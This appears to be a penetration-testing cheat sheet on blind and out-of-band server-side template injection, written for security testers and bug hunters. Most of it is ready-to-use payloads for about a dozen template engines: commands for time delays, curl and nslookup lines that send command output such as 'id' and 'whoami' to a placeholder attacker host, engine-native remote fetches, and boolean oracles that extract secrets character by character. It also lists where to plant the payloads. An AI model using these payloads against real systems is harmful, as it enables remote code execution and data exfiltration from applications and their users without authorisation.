# Blind & out-of-band SSTI

When the template renders somewhere you cannot see the result — an email/PDF/report
generated asynchronously, a background worker, a value shown only to another user, or a
page that swallows the output — you prove and exploit SSTI through **side channels**:
a measurable **time delay** or an **out-of-band (OOB)** callback to your own host.
Sources: [Check Point 2024 SSTI survey](https://research.checkpoint.com/2024/server-side-template-injection-transforming-web-applications-from-assets-to-liabilities/),
[Intigriti — SSTI guide](https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-server-side-template-injection-ssti),
[PortSwigger — Collaborator](https://portswigger.net/burp/documentation/collaborator).

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## 1. When to suspect blind SSTI

- The input is a **name/company/subject/signature** that lands in a generated email,
  invoice, PDF, or an admin dashboard you don't control.
- The endpoint returns `200`/`202` with no reflection, but a worker processes the value.
- A value is rendered only in **another user's** view (stored, templated notifications).
- You see a template eval in one spot but the specific sink discards output.

Plant a **unique marker per location** so a fire tells you exactly which field triggered.

## 2. Time-based confirmation (no output needed) ★

Induce a delay and compare response time to a baseline. Keep the sleep short (5–10s) and
run it 2–3× to rule out jitter.

```
▸ Jinja2:     {{lipsum.__globals__.os.popen('sleep 10').read()}}
▸ Jinja2 stmt:{% if lipsum.__globals__.os.popen('sleep 10').read() %}x{% endif %}
▸ Mako:       <%import os%>${os.popen('sleep 10').read()}
▸ Twig:       {{['sleep 10']|map('system')|join}}
▸ Smarty:     {system('sleep 10')}
▸ Freemarker: ${"freemarker.template.utility.Execute"?new()("sleep 10")}
▸ Velocity:   $class.inspect("java.lang.Runtime").type.getRuntime().exec("sleep 10").waitFor()
▸ Thymeleaf:  __${T(java.lang.Runtime).getRuntime().exec("sleep 10").waitFor()}__::.x
▸ Groovy:     ${"sleep 10".execute().waitFor()}
▸ ERB:        <%= `sleep 10` %>
▸ Node:       {{range.constructor("global.process.mainModule.require('child_process').execSync('sleep 10')")()}}
```
⚑ On Windows targets use `timeout /t 10` or `ping -n 11 127.0.0.1` instead of `sleep`.
⚑ A pure *engine* delay (no OS access) can also be forced (huge loop / big range) to prove
template eval even when command exec is blocked:
```
Jinja2: {% for i in range(100000000) %}{% endfor %}      Twig: {{ 10000000000 ** 10000 }}
```

## 3. OOB callback — DNS / HTTP exfiltration ★

Best signal: the target reaches *your* host. Use Burp **Collaborator**, **interactsh**, or
your own logging DNS/HTTP endpoint as `‹YOUR-OOB-HOST›`.

```
▸ HTTP (carries command output in the path):
  Jinja2:     {{lipsum.__globals__.os.popen('curl http://‹YOUR-OOB-HOST›/$(id|base64)').read()}}
  Twig:       {{['curl http://‹YOUR-OOB-HOST›/`id`']|map('system')}}
  Freemarker: ${"freemarker.template.utility.Execute"?new()("curl http://‹YOUR-OOB-HOST›/`id`")}
  Node:       {{range.constructor("global.process.mainModule.require('child_process').execSync('curl http://‹YOUR-OOB-HOST›/')")()}}

▸ DNS (works even when egress HTTP is blocked; subdomain carries data):
  nslookup `whoami`.‹YOUR-OOB-HOST›           (Linux via popen)
  {{lipsum.__globals__.os.popen('nslookup `whoami`.‹YOUR-OOB-HOST›').read()}}

▸ Engine-native HTTP (no shell — proves SSRF + confirms eval):
  Freemarker: <#include "http://‹YOUR-OOB-HOST›/fm">
  Twig:       {{source('http://‹YOUR-OOB-HOST›/twig')}}
  Jinja2:     {{lipsum.__globals__.__builtins__.__import__('urllib.request').request.urlopen('http://‹YOUR-OOB-HOST›/j')}}
```

⚑ Base64/hex-encode command output before putting it in a DNS label (labels are
case-insensitive and limited to 63 chars; split long output across labels).

## 4. Boolean/error oracles (char-by-char when timing is noisy)

If you can distinguish two response states (length, status, a word present), extract data
one condition at a time:
```
Jinja2: {% if lipsum.__globals__.os.popen('id').read()[0]=='u' %}A{% else %}B{% endif %}
Velocity: #if($class.inspect("java.lang.System").type.getProperty("user.name").startsWith("r"))Y#{else}N#end
```
Slow but reliable for a single high-value secret (user, a flag, a hash prefix).

## 5. Where to plant blind payloads

Name / company / address fields · email subject & display name · support-ticket subject
and body · chat messages · User-Agent / Referer / `X-Forwarded-*` headers · filenames and
document metadata (EXIF author, PDF title) · coupon / referral codes · webhook/callback
URLs · anything that flows into a **generated document, notification, or internal
dashboard**. Tag each with a per-location marker.

## 6. Turning blind confirmation into impact

Once a `sleep` or OOB callback fires, you have proven code execution — escalate exactly as
in `09-exploitation-and-impact.md`, but keep exfil to your own host and read a single
benign file (`/etc/hostname`) rather than dumping sensitive data to prove it. State in the
report that the vector is blind and was confirmed via time delay + OOB callback.

---

## Blind triage

1. No reflection? Try the **engine delay** (`§2` loop) to prove template eval even without
   OS access, then the **command `sleep`** to prove RCE.
2. Add an **OOB callback** (`§3`) — DNS first (most egress-friendly), then HTTP with
   encoded output.
3. If you need actual data and timing is noisy, use a **boolean/error oracle** (`§4`).
4. Document the side channel used; escalate responsibly (`09`).
